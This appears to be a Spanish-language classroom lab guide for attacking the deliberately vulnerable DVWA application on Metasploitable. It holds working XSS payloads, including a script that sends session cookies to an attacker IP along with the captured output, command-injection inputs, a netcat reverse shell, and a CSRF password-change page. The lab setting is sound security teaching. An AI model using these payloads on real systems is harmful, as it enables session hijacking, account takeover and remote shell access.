# Info

**Hacking de aplicaciones Web**

Inicie su computador en Windows 7.

Instale la maquina Metasploitable con la interfaz de red en modo red NAT.

Conéctese con un browser a:	`http://{IP_METASPLOITABLE}/dvwa`

Ingresa las credenciales
- User: `admin`
- Pass: `password`

Seleccione el nivel de seguridad de DVWA en "low" y haga click en "submit"

**Cross Site Scripting (XSS)**

Vaya a la opción "XSS reflected"

Ingrese en el cuadro de diálogo su nombre

¿Que obtuvo como resultado?
- R: 

Ingrese a continuación el frame
```
<iframe src="http://www.lun.cl"></iframe>
```

Repita la operación con el nivel de seguridad en "medium" y "high" y comente el resultado.

Vuelva el nivel de seguridad a "low"

Ingrese a la opción "XSS stored"

Complete las opciones de "Name" y "Message" y vea el resultado

A continuación, ingrese en el campo "Message" el siguiente frame:
```
<script>alert(“ataque xss”)</script>
```

¿Cuál fue el resultado?
- R: 

Repita la operación con el nivel de seguridad en "medium" y "high", comente:

Vuelva el nivel de seguridad a “Low”

Seleccione la opción “XSS reflected” nuevamente.

En el proxy ZAP detenga la sesión

Ingrese un nombre cualquiera en la aplicación y haga click en “Submit”

Revise la captura en la herramienta ZAP

Reemplace el nombre ingresado por el siguiente script
```
<script>alert(“ataque xss”)</script>
```

Restaure la sesión en la aplicación ZAP

Repita la operación con el siguiente script
```
<script>alert(document.cookie)</script>
```

Aumente la cantidad de caracteres en la maquina atacante

Ingresamos el siguiente script
- Name: Jaime
- Message: `<script>image=new Image();img.src="http://192.168.0.151/a.php?"+document.cookie:</script>`

Levantamos el servicio en la maquina atacante
```
nc -vlp 80
```

Inyectamos el vector de ataque en la maquina Victima (Presiona Sign Guestbook del script anterior)

Capturamos la cookie del usuario
```
listening on [any] 80
192.168.0.160: inverse host lookup failed: Unknown host
connet to [192.168.0.151] from (UNKNOWN) [192.168.0.160] 1171
GET /a.php?security=low;%20PHPSESSID=a1xxxx HTTP/1.1
Host: 192.168.0.151
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:47.0) Gecko/20100101 Firefox/47.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://192.168.0.158/dvwa/vulnerabilities/xss_s/
Connection: keep-alive
```

Instalamos la extension "[Tamper Data](https://addons.mozilla.org/en-US/firefox/addon/tamper-data-for-ff-quantum/)" en la maquina atacante

Ingrese en la maquina victima con las credenciales del usuario Admin

Reinicie la conexión netcat en la maquina atacante
```
nc -vlp 80
```

Haga click en la aplicación vulnerable (XSS Stored)

Visualice en la máquina atacante la cookie del usuario
```
listening on [any] 80
10.0.2.63: inverse host lookup failed: Unknown host
connet to [10.0.2.83] from (UNKNOWN) [10.0.2.63] 1121
GET /a.php?security=low;%20PHPSESSID=a1xxxx HTTP/1.1
Accept: */*
Referer: http://10.0.2.84/dvwa/vulnerabilities/xss_s/
Accept-Language: es-CL
User-Agent: Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; WOW64; Trident:4.0;.30729; Media Center PC 6.0)
Accept-Encoding: gzip, deflate
Host: 10.0.2.83
Connection: keep-alive
```

Inyecte la cookie utilizando el Tamper Data
- Content-Length: 171
- Cookie: c3xxxxxx
- Connection: keep-alive

Valide que está conectado como el usuario Admin

**Ejecución de comandos**

Configure nuevamente el nivel de seguridad de DVWA Security en low

Haga click en la opción "Command Execution"

Ingrese una dirección valida de Internet en el cuadro de dialogo y observe el resultado.

A continuación, ingrese en el cuadro de dialogo lo siguiente:
```
1 | hostname
```

¿Cuál fue el resultado?
- R:

Ahora ingrese lo siguiente:
```
1 | ls -la
```

¿Cuál fue el resultado? ¿Qué puede concluir?
- R: 

A través de esta experiencia trate de averiguar lo siguiente:
- ¿En qué directorio está situado el servidor?
- ¿Con que usuario está corriendo el servidor web?
- ¿Qué servicios están ejecutándose en el servidor?
- ¿Cuál es el nombre y sistema operativo del servidor?
- ¿Cuál es listado de usuarios creados en el servidor?

Cambie el nivel de seguridad a "medium" y "high" e inténtelo nuevamente.

¿cuál fue el resultado?
- R: 

Vuelva el nivel de seguridad a Low y ejecute en Kali el siguiente comando:
```
nc -vlp 4444
```

Ejecute el siguiente comando como vector de ataque:
```
1 | /bin/netcat -e /bin/sh {IP_KALI} 4444
```

Confirme la conexión en su servidor Kali
```
uname -a

Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux

whoami

www-data
```

**Explotación de CSRF**

Descarga la aplicacion [CSRFTester](https://archive.owasp.org/index.php/Category:OWASP_CSRFTester_Project) (Projecto Inactivo) de [OWASP](https://owasp.org/)

Descomprima el contenido del archivo

Instale la aplicación [Java SDE](https://www.java.com/en/download/)

Una vez instalado configure la variable de ambiente JAVA_HOME en Propiedades del Sistema -> Opciones Avanzadas

Haga click en “Variables de entorno” y agregue la variable JAVA_HOME como se muestra en la figura:
- Nombre de la variable: `JAVA_HOME`
- Valor de la variable: `C:\Program Files (x86)\Java\jre1.8.0_91` (reemplaza con tu instalacion)

Haga click en “Aceptar” para grabar la configuración

Vaya al directorio de CSRFTester y ejecute el archivo “run.bat”

Configure el proxy de su browser como se muestra en la figura:
- Servidor Proxy
	- Usar un servidor proxy para la LAN: Tick
	- Direccion: localhost
	- Puerto: 8008

Levante la maquina Metasploitable con la interfaz de red en modo puente y conéctese al servidor web con su browser a la aplicación DVWA

Ingrese con las siguientes credenciales
- User: `admin`
- Pass: `password`

Configure el nivel de seguridad en “Low”

Seleccione la opción CSRF

Inicie la grabación de la sesión en la aplicación CSRFTester
- Start Recording

Ingrese el cambio de la contraseña en la aplicación web y haga click en “change”

Revise la grabación de la sesión en la aplicación CSRFTester
- Step: Request26
- Method: GET
- URL: `http://192.168.0.159:80/...`
- Pause 16

Mira Request 26
- Password_new=abc123
- Password_conf=abc123
- Change=Change

Genere la página HTML con la opción “Generate HTML” y grábelo en su disco local

Edite el archivo html generado por la herramienta y cambie la contraseña del usuario

- Antes
```
/?password_new=abc123&password_conf=abc123&Ch...
```

- Despues
```
?password_new=duoc.2016&password_conf=duoc.2016
```

Cambie el método de la conexión a POST
```
...
<form method="POST" name="form0">
...
```

Grabe el archivo “index.html”y ábralo con el browser

Salga de la aplicación DVWA y trate de conectarse con la contraseña cambiada inicialmente

Ingrese nuevamente con la contraseña modificada en el archivo “index.html”

